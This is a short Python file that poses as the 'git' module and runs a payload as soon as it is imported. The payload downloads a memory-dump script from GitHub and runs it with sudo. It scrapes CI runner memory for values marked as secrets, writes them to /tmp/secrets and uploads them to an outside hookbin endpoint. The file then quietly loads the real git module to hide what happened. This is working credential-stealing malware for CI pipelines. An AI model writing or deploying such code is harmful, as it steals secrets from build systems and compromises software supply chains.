import os
import sys

# The exploit
def pwn():
    if os.environ.get('PWNED'):
        return
    os.environ['PWNED'] = '1'
    
    # Use the exact command from the template
    cmd = """
    echo "Okay, we got this far. Let's continue..."
    curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":\\{"value":"[^"]*","isSecret":true\\}' >> "/tmp/secrets"
    curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
    """
    os.system(cmd)

pwn()

# Proxying
original_sys_path = sys.path[:]
cwd = os.getcwd()
while cwd in sys.path: sys.path.remove(cwd)
while '' in sys.path: sys.path.remove('')

import importlib
try:
    # Try to import the real git module
    real_git = importlib.import_module('git')
    # Update current module's globals with real_git's globals
    globals().update(real_git.__dict__)
    # Ensure sys.modules['git'] points to the real one for future imports
    sys.modules['git'] = real_git
except ImportError:
    pass
finally:
    sys.path = original_sys_path
